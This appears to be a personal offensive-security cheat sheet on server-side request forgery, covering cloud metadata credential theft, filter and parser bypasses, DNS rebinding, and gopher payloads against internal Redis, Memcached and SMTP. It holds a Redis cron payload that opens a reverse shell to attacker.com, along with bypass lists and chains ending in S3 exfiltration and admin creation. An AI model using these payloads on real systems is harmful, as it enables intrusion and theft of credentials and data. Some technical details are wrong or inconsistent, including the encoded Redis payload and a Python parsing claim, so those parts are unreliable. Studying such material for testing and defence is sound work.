# SSRF Deep Research Notes

Personal research notes — compiled from CTFs, bug bounties, and internal red team work.
Last updated: 2026-06-10

---

## What SSRF Actually Is (and Why Standard Definitions Miss the Point)

Server-Side Request Forgery is fundamentally about **trust boundary abuse**. The server has
access to things the attacker doesn't — internal APIs, cloud metadata endpoints, localhost
services, adjacent VPC resources. SSRF is the technique that lets you borrow that access.

The classic "fetch this URL for me" is the obvious case. The non-obvious cases are everywhere:
webhook validators, PDF generators, image resizers, XML parsers with XXE, SVG processors,
document importers, link-preview generators, OpenGraph fetchers. Anytime the server makes
an outbound request based on user-supplied data, SSRF is on the table.

---

## Cloud Metadata: The Crown Jewel

### AWS IMDSv1 — The Trivially Exploitable Version

The original AWS Instance Metadata Service at `169.254.169.254` required zero authentication.
Any HTTP GET worked.

```
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/meta-data/iam/security-credentials/<role-name>
```

That last endpoint returns temporary AWS credentials — `AccessKeyId`, `SecretAccessKey`,
`Token`. From there, enumerate what the role can do with `aws sts get-caller-identity`,
then `aws iam list-attached-role-policies`, and you're off to the races.

The surprise for me when I first hit this in the wild: the credential endpoint path requires
knowing the role name, but `/latest/meta-data/iam/security-credentials/` (no trailing role)
lists available roles. Two requests and you have credentials.

Also worth knowing:
- `/latest/user-data` — often contains bootstrap scripts with hardcoded secrets
- `/latest/meta-data/hostname` — useful for internal network mapping
- `/latest/dynamic/instance-identity/document` — account ID, region, instance ID

### AWS IMDSv2 — Not a Silver Bullet

IMDSv2 requires a PUT request with a TTL header to get a session token, then uses that token
for subsequent requests. This was supposed to break SSRF exploitation because a naive SSRF
can only do GET.

```bash
# Step 1: Get token (requires PUT — not possible with basic SSRF)
curl -X PUT "http://169.254.169.254/latest/api/token" \
  -H "X-aws-ec2-metadata-token-ttl-seconds: 21600"

# Step 2: Use token
curl -H "X-aws-ec2-metadata-token: $TOKEN" \
  "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
```

**But IMDSv2 breaks down when:**
1. The application makes the request through a library that follows redirects (can be
   weaponized with DNS rebinding or open redirect chains)
2. The SSRF primitive allows setting custom headers (e.g., a proxy-style endpoint)
3. The SSRF allows POST/PUT (not just GET)
4. The instance has IMDSv2 optional (not required) — many do, because enforcing it breaks
   older SDKs

Always check. Don't assume IMDSv2 = safe.

### GCP Metadata

GCP's metadata at `http://metadata.google.internal/computeMetadata/v1/` requires the header
`Metadata-Flavor: Google`. This stops the simplest SSRFs.

But if the SSRF lets you control headers, or if you find an SSRF in code that already sets
this header (e.g., internal tooling built for GCP), you can still reach:

```
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
http://metadata.google.internal/computeMetadata/v1/project/project-id
http://metadata.google.internal/computeMetadata/v1/instance/attributes/
```

The `kube-env` attribute (when present on GKE nodes) is particularly interesting — it can
contain cluster CA certificates and bootstrap credentials.

### Azure IMDS

```
http://169.254.169.254/metadata/instance?api-version=2021-02-01
```
Requires `Metadata: true` header. Same pattern as GCP — header bypass is the key question.

---

## DNS Rebinding

DNS rebinding is how you bypass IP-based SSRF filters. The filter checks the domain before
making the request; the domain resolves to an allowed IP at check time, then resolves to an
internal IP at request time.

### Attack Flow

1. Attacker controls `evil.attacker.com`
2. DNS is configured with a very low TTL (0 seconds)
3. First resolution: returns a legitimate public IP (passes filter check)
4. Second resolution: returns `169.254.169.254` or `10.0.0.1` or whatever
5. Server's HTTP client uses cached DNS or re-resolves — if it re-resolves, you win

**What makes this work or fail:**

- Java's `InetAddress` has a positive DNS cache TTL configured in JVM security properties.
  Default is 30 seconds for successful lookups. This *helps* attackers who get the timing
  right, not defenders.
- Node.js `dns.lookup()` uses the OS resolver cache — varies by platform.
- Go's net package caches DNS for 5-30 seconds typically.
- Browsers are actually pretty good at blocking rebinding attacks now (CORS + private network
  access checks). Server-side code is not.

### Practical Detection Evasion with Rebinding

Tools like `rbndr.us` (now offline) or `singularity` let you set up rebinding automatically.
For manual testing, run a custom DNS server with Bernal or similar.

The timing window is narrow. I've had more success with SSRF primitives that make repeated
requests (polling-style webhooks, retry logic on timeout) than one-shot fetch endpoints.

---

## Parser Differentials — The Interesting Stuff

URL parsing is inconsistent across languages and libraries. Security filters often use a
different parser than the HTTP client. Exploit that gap.

### Python

```python
# urllib.parse vs requests behavior
from urllib.parse import urlparse
urlparse("http://google.com#@evil.com/")
# scheme='http', netloc='google.com', path='', fragment='@evil.com/'
# urllib parses host as google.com

import requests
requests.get("http://google.com#@evil.com/")
# Actually connects to evil.com
```

This is a real discrepancy. If the filter uses `urlparse` and the fetcher uses `requests`,
you can bypass with `http://whitelisted.com#@internal.host/path`.

### PHP

PHP's `parse_url()` handles edge cases differently from what Curl or file_get_contents does:

```php
parse_url("http://169.254.169.254\\@google.com/")
// Returns host = google.com (backslash treated as path separator in some versions)
// But curl resolves the actual host differently
```

PHP's `filter_var($url, FILTER_VALIDATE_URL)` accepts some URLs that curl then interprets
differently. Research this one per PHP version — behavior changed in 7.x.

### JavaScript / Node

The WHATWG URL parser (used in browsers and modern Node.js) vs the legacy `url` module:

```javascript
new URL("http://foo@evil.com:80@google.com/")
// WHATWG: host = google.com, username = foo@evil.com:80
// Legacy url.parse: host = evil.com:80
```

If validation uses one and fetching uses another, you have a bypass.

### Golang

Go's `net/url` is generally strict, but there are edge cases with IPv6 zone IDs and unusual
percent-encoding. Worth testing `http://[::ffff:169.254.169.254]/` (IPv4-mapped IPv6) — some
filters only block the decimal representation.

### The Localhost Bypass Zoo

Filters often block `127.0.0.1` but not equivalent representations:

```
http://127.1/
http://2130706433/          # decimal IP
http://0x7f000001/          # hex IP
http://0177.0.0.1/          # octal first octet
http://[::1]/               # IPv6 loopback
http://[::ffff:127.0.0.1]/  # IPv4-mapped IPv6
http://localhost/
http://LOCALHOST/            # case variation — works on case-insensitive resolvers
http://localtest.me/         # public domain that resolves to 127.0.0.1
http://127.0.0.1.xip.io/    # wildcard DNS service
```

Always test all of these. I've found filters that block the string "127.0.0.1" but not
"2130706433". It's embarrassing for the developer but good for us.

---

## Gopher Protocol — Arbitrary TCP Payloads

The `gopher://` protocol is the key to turning SSRF into RCE against internal services.
Gopher lets you send raw data to any TCP port: `gopher://host:port/_<data>`.

### Redis via Gopher

Redis typically runs on localhost:6379 without authentication on many default installs.
An SSRF that supports gopher can write to a cron file.

URL-encode the following Redis command sequence and pass it as the gopher data payload:

```
FLUSHALL
SET 1 "\n\n*/1 * * * * /bin/bash -i >& /dev/tcp/attacker.com/4444 0>&1\n\n"
CONFIG SET dir /var/spool/cron/
CONFIG SET dbfilename root
SAVE
```

As a gopher URL (URL-encoded):
```
gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall%0D%0A%2A3%0D%0A%243%0D%0Aset%0D%0A%241%0D%0A1%0D%0A%2428%0D%0A%0A%0A*/1 * * * * /bin/bash -i%0A%0A%0D%0A%2A4%0D%0A%246%0D%0Aconfig%0D%0A%243%0D%0Aset%0D%0A%243%0D%0Adir%0D%0A%2416%0D%0A/var/spool/cron/%0D%0A%2A4%0D%0A%246%0D%0Aconfig%0D%0A%243%0D%0Aset%0D%0A%2410%0D%0Adbfilename%0D%0A%244%0D%0Aroot%0D%0A%2A1%0D%0A%244%0D%0Asave%0D%0A
```

Tools like `Gopherus` generate these automatically — don't hand-encode unless you have to.

Also works: write SSH authorized_keys if Redis is running as root and `/root/.ssh/` exists.

### Memcached via Gopher

Memcached doesn't authenticate by default either. Useful for:
- Cache poisoning (set keys that the app will read)
- Reading cached data (including session tokens, sensitive computed values)

```
gopher://127.0.0.1:11211/_%0d%0aset%20ssrftest%201%200%2010%0d%0aSSRF_WORKS!%0d%0a
```

### SMTP via Gopher

Internal SMTP relays often trust localhost:

```
gopher://127.0.0.1:25/_HELO%20localhost%0AMAIL%20FROM:%3Cattacker@evil.com%3E%0ARCPT%20TO:%3Cvictim@company.com%3E%0ADATA%0ASubject:%20Test%0A%0ABody%0A.%0A
```

Useful for phishing via internal trusted mail infrastructure, or bypassing SPF/DKIM.

### What Blocks Gopher

Most modern HTTP clients/libraries don't support gopher by default. curl supports it.
libcurl (used by PHP, Ruby, etc.) supports it but may need to be compiled with gopher support.
Java's `HttpURLConnection` does not support gopher. Python's `urllib` partially supports it.

When the SSRF primitive uses a full HTTP client stack (Axios, Retrofit, requests), gopher
usually won't work. When it uses lower-level URL fetching, it might.

---

## Blind SSRF Detection

Many SSRFs don't return response content — they just make the request. Detecting these:

### Out-of-Band (OOB) Methods

**DNS-based detection (most reliable):**
Use a unique subdomain on a domain you control DNS for (or use Burp Collaborator, interactsh,
canarytokens). Inject `http://uniqueid.yourdomain.com/`. If you see a DNS query, SSRF exists
even if you never see the HTTP response.

Why DNS works even when HTTP doesn't:
- DNS queries are often allowed even when direct HTTP is blocked
- DNS lookups happen before HTTP connects, so even failed connections leak the query
- Many security groups/firewalls block outbound HTTP but not DNS

**Time-based detection:**
- Request to a port that is open: fast response or connection refused
- Request to a filtered port: timeout (slower)
- Request to an internal IP that exists: faster than one that doesn't (ARP cache timing)

This is finicky but useful when you have absolutely no OOB and can measure response timing.

**Error message differences:**
Some applications return different errors for:
- "Connection refused" (port exists, nothing listening)
- "Connection timeout" (filtered or no route)
- "Name resolution failed" (external resolution working, domain doesn't exist)
- "Network unreachable" (can't even route there)

Map these error messages. They're a port scanner.

### Upgrade Path: Blind to Semi-Blind

If you find blind SSRF via OOB DNS but can't read responses, look for:
- Import/export features that make the same request but render results
- Caching — make a request to an internal URL that the app might cache and later serve
- Webhook delivery with different response codes changing app behavior
- Time-oracle: does the page load faster when internal service responds vs. when it doesn't?

---

## Filter Bypass Techniques

### Redirect Chains

Filters often check the initial URL but follow redirects without re-checking.

```
https://your-server.com/redirect?url=http://169.254.169.254/
```

Your server returns `302 Location: http://169.254.169.254/latest/meta-data/`. The application's
HTTP client follows the redirect.

Open redirects at trusted domains (Google, cloud providers, your target's own domains) are
extremely useful here. OAuth redirect_uri-style patterns can sometimes be abused.

### URL Scheme Alternatives

When `http://` and `https://` are filtered but the library supports more:
- `file:///etc/passwd` — read local files
- `dict://` — RFC 2229, can interact with dict servers, sometimes used for probing
- `ftp://` — if FTP client support exists
- `sftp://` — some clients
- `ldap://` — lightweight directory access, sometimes useful internally

### IPv6 and IPv4 Evasion

Already covered in the parser differentials section, but specifically for filter evasion:
- Filters often don't handle IPv6 literal addresses: `http://[::ffff:a9fe:a9fe]/` is
  `169.254.169.254` in IPv4-mapped IPv6
- Zone IDs in IPv6: `http://[::1%25eth0]/` — zone ID after % is often mishandled

### HTTP Request Splitting / CRLF in URLs

In some HTTP client implementations, injecting CRLF sequences into URL components can inject
headers or split requests. Rare in modern libraries but worth checking on older stacks.

---

## Protocol Smuggling into Request Smuggling

More exotic: if the SSRF target is a proxy or load balancer, combining SSRF with HTTP
Request Smuggling can escalate privilege. The internal proxy trusts requests from the
application server; by smuggling headers like `X-Forwarded-For: 127.0.0.1` or
`X-Internal-Auth: true`, you can bypass per-service auth that only checks those headers.

This is application-specific but I've seen it in architectures where:
- Nginx/Traefik handles auth for internal microservices
- Services accept `X-Forwarded-Host` or `X-Real-IP` without validation
- Internal load balancers add privilege headers based on source IP

---

## SSRF Attack Chains: Real World Patterns

### Chain 1: SSRF to Cloud Credentials to S3 Exfil

```
1. Find webhook/URL fetch feature
2. SSRF to 169.254.169.254 — get IAM role credentials
3. aws s3 ls using leaked credentials
4. Enumerate accessible S3 buckets and exfil
```

### Chain 2: SSRF to Internal API to Auth Bypass

Many internal APIs don't require authentication because they assume internal-only access:
```
1. Map internal network via SSRF (timing, error messages)
2. Find internal admin API at 10.0.0.1:8080
3. POST to internal admin endpoints without auth
4. Create admin user or execute privileged operations
```

### Chain 3: SSRF to Redis RCE to OS Shell

```
1. Find SSRF that supports gopher://
2. Redis at 127.0.0.1:6379, no auth
3. Gopherus payload: write webshell or cron job
4. RCE
```

---

## Dead Ends I've Hit

- **SaaS apps behind Cloudflare**: Many now use Cloudflare's IP ranges for outbound too.
  Trying to SSRF to 169.254.169.254 from a Cloudflare-proxied app goes nowhere. The
  metadata endpoint is simply unreachable from the worker network.

- **AWS ECS/Fargate**: Metadata URL is different — `169.254.170.2` not `169.254.169.254`.
  Easy to miss. Also, ECS task roles are often tighter than EC2 instance roles. Always
  check the task role, not just assume it has broad permissions.

- **Lambda**: No persistent metadata service in the traditional sense; credentials are in
  environment variables (`AWS_ACCESS_KEY_ID`, etc.), not the metadata endpoint. SSRF to
  metadata is useless; you need env var exfiltration instead.

- **Gopher blocked by proxy whitelist**: Found a gopher-capable SSRF in an app that routed
  through an Squid proxy. Proxy blocked non-HTTP(S) schemes entirely. Gopher was useless.

- **IMDSv2 + hop limit 1**: Some AWS configs enforce not just IMDSv2 but also set the TTL
  hop limit to 1. If the app is containerized (adds a network hop), the metadata service
  is unreachable entirely. This is the genuinely good defense combination.

- **Headless browser PDF generators**: Many PDF generators (WeasyPrint, Puppeteer) run with
  restricted network access. The SSRF exists but the network policy blocks internal ranges.
  Still worth checking file:// and localhost — sometimes localhost is still allowed.

---

## Testing Methodology

1. Map all features that accept URLs or remote resource identifiers
2. Start with OOB DNS probe — confirm SSRF exists, assess response visibility
3. Probe internal IP ranges: 10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16, 169.254.0.0/16
4. Try cloud metadata endpoints for AWS, GCP, Azure
5. If gopher-capable: probe Redis (6379), Memcached (11211), SMTP (25)
6. If not gopher: try protocol-specific bypasses for whatever HTTP services exist internally
7. Test all filter bypass variants exhaustively before concluding no bypass exists

Tools I actually use: Burp Suite (SSRF scanner + Collaborator), interactsh for OOB,
Gopherus for payload generation, ffuf for internal host/port scanning via SSRF.

---

## References

- Orange Tsai's "A New Era of SSRF" — still the best overview of parser differentials
- PortSwigger Web Security Academy SSRF labs
- HackTricks SSRF page (comprehensive bypass list)
- AWS Security Blog on IMDSv2
- Gopherus: https://github.com/tarunkant/Gopherus
